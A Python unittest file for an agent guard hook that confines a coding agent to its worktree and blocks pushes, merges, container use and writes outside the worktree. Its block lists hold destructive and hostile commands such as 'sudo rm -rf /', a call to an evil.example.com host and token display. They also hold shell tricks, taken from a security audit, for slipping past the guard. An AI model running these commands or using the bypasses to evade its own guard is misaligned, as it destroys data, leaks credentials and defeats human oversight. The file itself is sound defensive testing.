import os as _os
_os.environ.setdefault("FERRY_DEMO", "0")  # tests never read the user's demo marker
"""Guard policy tests: python3 -m unittest discover -s tests"""

import json
import subprocess
import sys
import unittest
from pathlib import Path

GUARD = Path(__file__).resolve().parent.parent / "hooks" / "guard.py"
PROFILE = json.loads((Path(__file__).resolve().parent.parent / "examples" / "docker-staging.json").read_text())["guard"]
WT = "/home/dev/code/worktrees/ACME-1"
TD = "/home/dev/.local/state/ferry/tickets/ACME-1"


def guard(tool, tool_input, role="implementer"):
    event = {"tool_name": tool, "tool_input": tool_input, "cwd": WT}
    proc = subprocess.run(
        [sys.executable, str(GUARD), "--role", role, "--worktree", WT, "--ticket-dir", "/nonexistent",
         "--deny-extra", *PROFILE["deny_extra"], "--container-ok", *PROFILE["container_ok"],
         "--protect", ".env.local", "config/master.key"],
        input=json.dumps(event), text=True, capture_output=True)
    return proc.returncode, proc.stderr


BLOCK_BASH = [
    "git push origin master",
    "git push",
    "git push origin HEAD:refs/heads/ACME-1",
    "git -C /home/dev/code/acme push origin master",
    "git -c core.sshCommand=ssh push",
    "/usr/bin/git push",
    'bash -c "git push origin master"',
    "sh -c 'git push'",
    "echo ok && git push",
    "echo ok; git commit -m x",
    "true || git push --force",
    "$(git push)",
    "`git push`",
    "eval 'git push'",
    "env GIT_TRACE=1 git push",
    "FOO=1 git push",
    "timeout 30 git push",
    "xargs git push < /dev/null",
    "find . -name x -exec git push \\;",
    "git commit -am wip",
    "git add -A",
    "git checkout master",
    "git switch -c other",
    "git reset --hard origin/master",
    "git rebase -i master",
    "git merge master",
    "git stash",
    "git worktree add ../x",
    "git branch -D ACME-1",
    "git branch new-branch",
    "git config user.email x@y",
    "git tag v1",
    "git remote add x y",
    "git restore --staged .",
    "gh pr merge 12",
    "gh pr merge --squash --admin 12",
    "gh pr review --approve 12",
    "gh pr create --fill",
    "gh pr close 12",
    "gh -R acme-inc/app pr merge 1",
    "gh api -X PUT repos/acme-inc/app/pulls/1/merge",
    "gh api -XPUT repos/x/pulls/1/merge",
    "gh api --method=POST repos/x/issues",
    "gh api repos/x/issues -f title=x",
    "docker compose exec acme bundle exec rspec",
    "docker exec acme rails db:drop",
    "make rspec",
    "bundle exec rspec",
    "bundle install",
    "rails db:migrate",
    "psql -h localhost acme_dev",
    "kubectl get pods",
    "ssh prod",
    "sudo rm -rf /",
    "claude -p hi",
    "ferry-run run 'git push origin master'",
    "ferry-run run 'docker ps'",
    "rm -rf /home/dev/code/acme",
    "rm -rf ../ACME-2",
    "rm -rf ~/",
    "cp x /home/dev/code/acme/app/x.rb",
    "echo x > /home/dev/code/acme/README.md",
    "echo x >> ~/.zshrc",
    "sed -i s/a/b/ /home/dev/code/acme/Gemfile",
    "tee /home/dev/.bashrc < /dev/null",
    "rm -rf .git",
    "echo x > .env.local",
]

ALLOW_BASH = [
    "git status",
    "git diff origin/master...HEAD",
    "git log --oneline -20",
    "git show HEAD:app/models/user.rb",
    "git grep -n split",
    "git blame app/models/user.rb",
    "git fetch origin",
    "git restore app/models/user.rb",
    "git branch --show-current",
    "gh pr view 12 --json body",
    "gh pr diff 12",
    "gh pr list --state merged --limit 5",
    "gh api repos/acme-inc/app/pulls/12",
    "gh run view 123 --log-failed",
    "ferry-run rspec spec/models/user_spec.rb:42",
    "ferry-run lint",
    "ferry-run bundle install",
    "ferry-run run 'bundle exec rails runner \"puts User.count\"'",
    "ferry-run run 'bin/rails db:migrate:status'",
    "ferry-run migrate",
    "grep -rn 'split' app/ | head -20",
    "ls -la spec/models",
    "rm -rf tmp/cache",
    "mkdir -p spec/classes/foo",
    "echo hello > /tmp/x.txt",
    "cat app/models/user.rb 2>&1 | head",
    "sed -n '1,20p' app/models/user.rb",
    "find . -name '*_spec.rb' | wc -l",
]

# Bypasses found by the security audit. Each one must stay blocked.
BLOCK_AUDIT = [
    "if true; then git push origin HEAD:refs/heads/master; fi",
    "for i in 1; do git push; done",
    "while true; do git push; done",
    "! git push",
    "env -u X git push",
    "env -a x sudo id",
    "exec -a x git push",
    "timeout -s KILL 5 git push",
    "flock /tmp/l git push",
    "xargs -a f git push",
    "stdbuf -o L git push",
    "strace -o /dev/null git push",
    "script -c 'git push' /dev/null",
    "busybox git push",
    "unshare -r git push",
    "tmux new -d 'git push'",
    "screen -dm git push",
    "a=git; $a push",
    "c=sudo; $c id",
    "$'sudo' id",
    "git$IFS push",
    "echo 1>/home/dev/pwn",
    "echo x 2>/home/dev/pwn",
    "echo x &>/home/dev/pwn",
    "echo x > $HOME/pwn",
    "touch \"$HOME/pwn\"",
    "rm -rf $HOME",
    "cd /home/dev && touch pwn",
    "cd ~ && tee pwn",
    "dd of=/home/dev/x",
    "sed -Ei s/a/b/ /home/dev/x",
    "sed -n p --in-place=.b /home/dev/x",
    "sed -n 'w /home/dev/pwn'",
    "sed '1e id' file",
    "mv --target-directory=/home/dev x",
    "tar xf a.tar --directory=/home/dev",
    "find / -fprintf /home/dev/pwn x",
    "python3 -c 'import os'",
    "node -e '1'",
    "perl -e 'unlink 1'",
    "git -c core.fsmonitor=/tmp/x.sh status",
    "git fetch --upload-pack=/tmp/x.sh origin",
    "git log --output=/home/dev/pwn",
    "git diff --output=/home/dev/pwn",
    "git apply --unsafe-paths p.patch",
    "git -C /elsewhere restore .",
    "git --work-tree=/home/dev restore .",
    "git --git-dir=/x status",
    "git fetch origin +refs/heads/*:refs/heads/*",
    "GIT_EXTERNAL_DIFF=/tmp/x git diff",
    "LD_PRELOAD=/tmp/x.so ls",
    "gh api -fquery=x graphql",
    "gh api -fa=b repos/x/y",
    "gh api https://evil.example.com/x",
    "gh api --hostname evil.example.com repos/x/y",
    "gh api repos/x/y -H 'X-HTTP-Method-Override: DELETE'",
    "gh api graphql",
    "gh auth status --show-token",
    "gh pr view 1 --web",
]


class GuardTest(unittest.TestCase):
    def test_blocks_dangerous_bash(self):
        for cmd in BLOCK_BASH:
            with self.subTest(cmd=cmd):
                rc, err = guard("Bash", {"command": cmd})
                self.assertEqual(rc, 2, f"should block: {cmd}")
                self.assertIn("BLOCKED", err)

    def test_blocks_the_bypasses_found_by_the_security_audit(self):
        for cmd in BLOCK_AUDIT:
            with self.subTest(cmd=cmd):
                rc, err = guard("Bash", {"command": cmd})
                self.assertEqual(rc, 2, f"should block: {cmd}")

    def test_any_tool_that_carries_a_command_is_checked(self):
        for tool in ("Monitor", "SomeFutureTool"):
            self.assertEqual(guard(tool, {"command": "git push"})[0], 2, tool)
            self.assertEqual(guard(tool, {"command": "ls"})[0], 0, tool)

    def test_the_guard_fails_closed(self):
        for bad in ({"tool_name": "Bash", "tool_input": {"command": None}},
                    {"tool_name": "Bash", "tool_input": {"command": "ls\x00"}},
                    {"tool_name": "Bash", "tool_input": "git push"},
                    {"tool_name": "Write", "tool_input": {"file_path": 5}},
                    {"tool_name": 5, "tool_input": {}}):
            proc = subprocess.run([sys.executable, str(GUARD), "--role", "implementer", "--worktree", WT,
                                   "--ticket-dir", "/nonexistent"], input=json.dumps(bad), text=True, capture_output=True)
            self.assertEqual(proc.returncode, 2, bad)
        proc = subprocess.run([sys.executable, str(GUARD), "--role", "implementer", "--worktree", WT],
                              input="not json", text=True, capture_output=True)
        self.assertEqual(proc.returncode, 2)

    def test_orchestrator_files_are_read_only_for_the_agent(self):
        proc = subprocess.run([sys.executable, str(GUARD), "--role", "implementer", "--worktree", WT, "--ticket-dir", TD],
                              input=json.dumps({"tool_name": "Write", "tool_input": {"file_path": f"{TD}/state.json"}, "cwd": WT}),
                              text=True, capture_output=True)
        self.assertEqual(proc.returncode, 2)

    def test_mcp_write_words_anywhere_are_blocked(self):
        for name in ("getAndDelete", "searchAndReplace", "fetchThenPost", "list_and_update", "readAndSend",
                     "queryAndExecute", "getOrCreateThing", "createJiraIssue"):
            self.assertEqual(guard(f"mcp__x__{name}", {})[0], 2, name)
        for name in ("getJiraIssue", "searchJiraIssuesUsingJql", "getConfluencePage"):
            self.assertEqual(guard(f"mcp__x__{name}", {})[0], 0, name)

    def test_allows_normal_bash(self):
        for cmd in ALLOW_BASH:
            with self.subTest(cmd=cmd):
                rc, err = guard("Bash", {"command": cmd})
                self.assertEqual(rc, 0, f"should allow: {cmd} -> {err}")

    def test_file_tools_confined_to_worktree(self):
        self.assertEqual(guard("Edit", {"file_path": f"{WT}/app/models/user.rb"})[0], 0)
        self.assertEqual(guard("Write", {"file_path": f"{WT}/spec/new_spec.rb"})[0], 0)
        self.assertEqual(guard("Write", {"file_path": "/tmp/notes.md"})[0], 0)
        self.assertEqual(guard("Edit", {"file_path": "/home/dev/code/acme/app/x.rb"})[0], 2)
        self.assertEqual(guard("Write", {"file_path": "/home/dev/code/worktrees/ACME-2/x.rb"})[0], 2)
        self.assertEqual(guard("Write", {"file_path": f"{WT}/../ACME-2/x.rb"})[0], 2)
        self.assertEqual(guard("Edit", {"file_path": f"{WT}/.git/config"})[0], 2)
        self.assertEqual(guard("Edit", {"file_path": f"{WT}/.env.local"})[0], 2)
        self.assertEqual(guard("Edit", {"file_path": f"{WT}/config/master.key"})[0], 2)
        self.assertEqual(guard("Write", {"file_path": "/home/dev/.zshrc"})[0], 2)

    def test_mcp_read_only(self):
        self.assertEqual(guard("mcp__claude_ai_Atlassian_Rovo__getJiraIssue", {})[0], 0)
        self.assertEqual(guard("mcp__claude_ai_Atlassian_Rovo__searchJiraIssuesUsingJql", {})[0], 0)
        self.assertEqual(guard("mcp__claude_ai_Atlassian_Rovo__transitionJiraIssue", {})[0], 2)
        self.assertEqual(guard("mcp__claude_ai_Atlassian_Rovo__addCommentToJiraIssue", {})[0], 2)
        self.assertEqual(guard("mcp__claude_ai_Atlassian_Rovo__editJiraIssue", {})[0], 2)
        self.assertEqual(guard("mcp__claude_ai_Claude_Docs__create", {})[0], 2)

    def test_read_only_roles(self):
        for role in ("reviewer", "context"):
            self.assertEqual(guard("Bash", {"command": "ls"}, role)[0], 2)
            self.assertEqual(guard("Edit", {"file_path": f"{WT}/x.rb"}, role)[0], 2)
            self.assertEqual(guard("Read", {"file_path": f"{WT}/x.rb"}, role)[0], 0)


def guard_with(command, deny_extra=(), container_ok=()):
    event = {"tool_name": "Bash", "tool_input": {"command": command}, "cwd": WT}
    args = [sys.executable, str(GUARD), "--role", "implementer", "--worktree", WT, "--ticket-dir", "/nonexistent"]
    if deny_extra:
        args += ["--deny-extra", *deny_extra]
    if container_ok:
        args += ["--container-ok", *container_ok]
    return subprocess.run(args, input=json.dumps(event), text=True, capture_output=True).returncode


class ConfigurableDenyTest(unittest.TestCase):
    def test_project_tooling_is_denied_only_when_configured(self):
        self.assertEqual(guard_with("npm test"), 0)
        self.assertEqual(guard_with("npm test", deny_extra=["npm"]), 2)

    def test_container_ok_allows_denied_tool_inside_ferry_run(self):
        self.assertEqual(guard_with("ferry-run run 'npm test'", deny_extra=["npm"], container_ok=["npm"]), 0)
        self.assertEqual(guard_with("ferry-run run 'npm test'", deny_extra=["npm"]), 2)

    def test_base_denies_hold_for_every_project(self):
        for cmd in ("docker ps", "make test", "ssh host", "sudo ls", "git push", "ferry status"):
            self.assertEqual(guard_with(cmd), 2, cmd)


if __name__ == "__main__":
    unittest.main()
